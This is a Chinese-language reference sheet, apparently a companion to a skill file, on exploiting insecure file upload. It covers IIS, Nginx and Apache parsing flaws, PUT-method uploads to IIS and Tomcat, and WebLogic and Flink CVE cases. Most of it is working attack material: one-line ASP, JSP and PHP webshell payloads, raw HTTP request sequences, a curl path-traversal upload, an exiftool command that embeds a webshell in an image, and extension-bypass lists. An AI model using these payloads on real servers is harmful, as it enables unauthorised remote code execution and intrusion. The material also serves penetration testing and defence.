# 不安全文件上传 — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含解析漏洞、PUT 方法攻击与 CVE 案例研究。
## 1. Web 服务器解析漏洞

解析漏洞会让 Web 服务器把上传的文件当作代码执行，即使文件带有看似"安全"的扩展名：

### IIS 解析

| 技术 | 示例 | 机制 |
|---|---|---|
| 目录解析 | 上传到 `x.asp/` 目录 | IIS 6 将 `.asp` 目录中的文件当作 ASP 处理 |
| 分号截断 | `shell.asp;.jpg` | IIS 6 在 `;` 处截断 → 按 ASP 执行 |
| Unicode 空格 | `shell.asp%20` | IIS 忽略末尾的编码空格 |

### Nginx 解析（CGI 配置错误）

```text
# 上传：avatar.jpg（在 EXIF 中或追加嵌入 PHP 代码）
# 访问：/uploads/avatar.jpg/.php
# 或：/uploads/avatar.jpg%00.php（空字节，旧版本）
```

由 php.ini 中的 `cgi.fix_pathinfo=1` 加上错误的 Nginx `location` 配置导致。

### Apache 解析

| 技术 | 示例 | 机制 |
|---|---|---|
| 多扩展名 | `shell.php.jpg` | 若配置了 `AddHandler php-script .php`，Apache 会处理文件名中任意位置的 `.php` |
| 换行绕过（CVE-2017-15715） | `shell.php\n`（`0x0A`） | `<FilesMatch>` 的正则使用 `$`，而 `$` 会在 `\n` 之前匹配 |
| 上传 `.htaccess` | 上传包含 `AddType application/x-httpd-php .jpg` 的 `.htaccess` | 所有 `.jpg` 文件都按 PHP 执行 |

### 利用流程

```
1. 以可触发解析漏洞的文件名上传：shell.php.jpg
2. 服务器存储该文件（通过了 "jpg" 扩展名校验）
3. 访问该文件的 URL
4. Web 服务器因解析漏洞将其当作 PHP 解析 → RCE
```## 2. PUT 方法利用

### IIS PUT + COPY/MOVE

启用了 WebDAV 且具备写权限的 IIS 可先通过 PUT 上传文件，再重命名：

```bash
# 第 1 步：PUT 一个文本文件（被允许）
PUT /test.txt HTTP/1.1
Content-Type: text/plain

<%eval request("cmd")%>

# 第 2 步：COPY/MOVE 到 .asp 扩展名
COPY /test.txt HTTP/1.1
Destination: /shell.asp

# 第 3 步：访问 shell
GET /shell.asp?cmd=whoami
```

### Tomcat PUT（CVE-2017-12615）

当 `web.xml` 中 Tomcat 的 `readonly` 参数为 `false` 时：

```bash
# 直接 PUT .jsp 会被拦截
PUT /shell.jsp HTTP/1.1
→ 403 Forbidden

# 用结尾斜杠绕过：
PUT /shell.jsp/ HTTP/1.1
Content-Type: application/octet-stream

<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>
→ 201 Created

# 或使用 Windows 风格：
PUT /shell.jsp::$DATA HTTP/1.1
```## 3. CVE 案例：WebLogic 任意文件上传（CVE-2018-2894）

WebLogic 的 Web Service Test Page 允许未认证的文件上传：

```
# 端点（当测试页启用时）：
/ws_utc/config.do
# 或：/ws_utc/resources/setting/keystore

# 将 JSP webshell 作为 "keystore" 文件上传
# 该文件被存储到可通过 Web 访问的路径
# 访问：/ws_utc/css/config/keystore/TIMESTAMP_FILENAME.jsp
```## 4. CVE 案例：Apache Flink 文件上传（CVE-2020-17518）

Flink 的 REST API 允许上传 JAR，且文件名中可包含路径穿越：

```bash
# 使用包含路径穿越的构造文件名上传：
curl -X POST http://TARGET:8081/jars/upload \
  -F 'jarfile=@shell.jar;filename=../../../../../../tmp/shell.jar'
```## 5. 文件上传 + 解析漏洞组合链

最可靠的上传到 RCE 的链会同时利用两者：

```
1. 上传：内嵌 PHP 代码的图片（例如放在 EXIF Comment 中）
   exiftool -Comment='<?php system($_GET["c"]); ?>' photo.jpg

2. 利用解析漏洞使其按 PHP 执行：
   - Nginx：/uploads/photo.jpg/.php
   - Apache：重命名为 photo.php.jpg
   - IIS：上传到 x.asp/ 目录

3. 带上命令参数访问：
   GET /uploads/photo.jpg/.php?c=id
```## 6. 扩展名绕过参考

```text
# PHP 替代扩展名：
.php  .php3  .php4  .php5  .phtml  .pht  .phps  .phar

# ASP 替代扩展名：
.asp  .aspx  .asa  .cer  .cdx  .ashx  .asmx

# JSP 替代扩展名：
.jsp  .jspx  .jsw  .jsv  .jspf

# 大小写变体：
.pHp  .PhP  .PHP  .Asp  .aSp

# 双扩展名：
.php.jpg  .php.png  .php.txt  .asp;.jpg

# 空字节（旧版本）：
.php%00.jpg  .php\x00.jpg
```
